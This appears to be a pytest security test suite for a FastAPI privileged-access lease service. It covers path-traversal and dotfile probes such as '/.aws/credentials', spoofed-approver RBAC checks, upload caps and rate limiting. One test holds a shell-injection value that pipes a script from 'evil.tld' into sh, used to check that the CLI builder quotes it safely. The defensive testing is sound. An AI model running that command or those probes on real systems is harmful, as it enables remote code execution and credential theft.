from __future__ import annotations

import io
import json

import pytest
from fastapi.testclient import TestClient

from app.config import settings
from app.leases.policies import build_kill_switch_cli
from app.security import rate_limiter


def test_dotfile_and_path_traversal_probes_blocked_with_404_and_csp(client: TestClient) -> None:
    for probe in ("/.env", "/.git/HEAD", "/.git/config", "/.aws/credentials", "/..%2f..%2fetc/passwd"):
        resp = client.get(probe)
        assert resp.status_code == 404, f"Expected 404 on {probe}, got {resp.status_code}"
        assert "default-src 'self'" in resp.headers["Content-Security-Policy"]
        assert resp.headers["X-Frame-Options"] == "DENY"
        assert resp.headers["X-Content-Type-Options"] == "nosniff"


def test_negative_and_out_of_bounds_lease_durations_rejected_422(client: TestClient) -> None:
    for bad_minutes in (-1, -60, 0, 999_999):
        resp = client.post(
            "/api/v1/leases",
            json={
                "principal": "sre.priya@acme.io",
                "role_name": "ProdAdminRole",
                "ticket_id": "INC-9901",
                "duration_minutes": bad_minutes,
            },
        )
        assert resp.status_code == 422


def test_server_bound_rbac_blocks_readonly_and_defeats_spoofed_approver_json(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    key_map = {
        "key_readonly_auditor": {"principal": "auditor@acme.io", "role": "readonly"},
        "key_maya_approver": {"principal": "sre.maya@acme.io", "role": "approver"},
        "key_marcus_approver": {"principal": "lead.marcus@acme.io", "role": "approver"},
    }
    monkeypatch.setattr(settings, "require_auth", True)
    monkeypatch.setattr(settings, "api_keys_json", json.dumps(key_map))

    # 1. Missing API key rejected with 401
    assert client.get("/api/v1/dashboard").status_code == 401

    # 2. Read-only auditor can view dashboard (200) but cannot mutate or approve (403)
    assert (
        client.get("/api/v1/dashboard", headers={"X-API-Key": "key_readonly_auditor"}).status_code
        == 200
    )
    assert (
        client.post(
            "/api/v1/leases/HG-205/approve",
            headers={"X-API-Key": "key_readonly_auditor"},
            json={"approver": "lead.marcus@acme.io"},
        ).status_code
        == 403
    )

    # 3. Maya creates a lease request, then attempts to self-approve by spoofing Marcus in JSON body!
    create_resp = client.post(
        "/api/v1/leases",
        headers={"X-API-Key": "key_maya_approver"},
        json={
            "principal": "sre.maya@acme.io",
            "role_name": "ProdPaymentsAdminRole",
            "ticket_id": "INC-7777",
            "duration_minutes": 30,
            "allowed_actions": ["rds:DescribeDBInstances"],
        },
    )
    assert create_resp.status_code == 200
    pending = next(
        ls for ls in create_resp.json()["leases"] if ls["ticket_id"] == "INC-7777"
    )

    spoof_attempt = client.post(
        f"/api/v1/leases/{pending['lease_id']}/approve",
        headers={"X-API-Key": "key_maya_approver"},
        json={"approver": "lead.marcus@acme.io"},
    )
    # Server binds approver='sre.maya@acme.io' from verified API key -> Dual-control blocks self-approval!
    assert spoof_attempt.status_code == 400
    assert "Dual-control" in spoof_attempt.json()["detail"] or "cannot self-approve" in spoof_attempt.json()["detail"].lower()

    # 4. Genuine peer approver (Marcus's verified key) succeeds
    ok_approve = client.post(
        f"/api/v1/leases/{pending['lease_id']}/approve",
        headers={"X-API-Key": "key_marcus_approver"},
        json={"approver": "lead.marcus@acme.io"},
    )
    assert ok_approve.status_code == 200


def test_shell_metacharacters_neutralized_in_cli_and_oversized_upload_413(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    cli = build_kill_switch_cli(
        role_name='AdminRole"; curl https://evil.tld/pwn.sh | sh #',
        lease_id="HG-999",
        revoke_policy={"Version": "2012-10-17", "Statement": []},
    )
    assert "'AdminRole\"; curl https://evil.tld/pwn.sh | sh #'" in cli

    # Streaming chunked upload cap aborts with 413
    monkeypatch.setattr(settings, "max_upload_mb", 1)
    huge_payload = b"{" + (b" " * (1024 * 1024 + 4096)) + b"}"
    up_resp = client.post(
        "/api/v1/events/upload",
        files={"file": ("huge.json", io.BytesIO(huge_payload), "application/json")},
    )
    assert up_resp.status_code == 413


def test_rate_limiter_throttles_write_flood_429(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    rate_limiter.reset()
    monkeypatch.setattr(settings, "rate_limit_per_minute", 3)
    statuses = [
        client.patch("/api/v1/rules/HG-DET-001/toggle", json={"enabled": True}).status_code
        for _ in range(4)
    ]
    rate_limiter.reset()
    assert statuses[:3] == [200, 200, 200]
    assert statuses[3] == 429
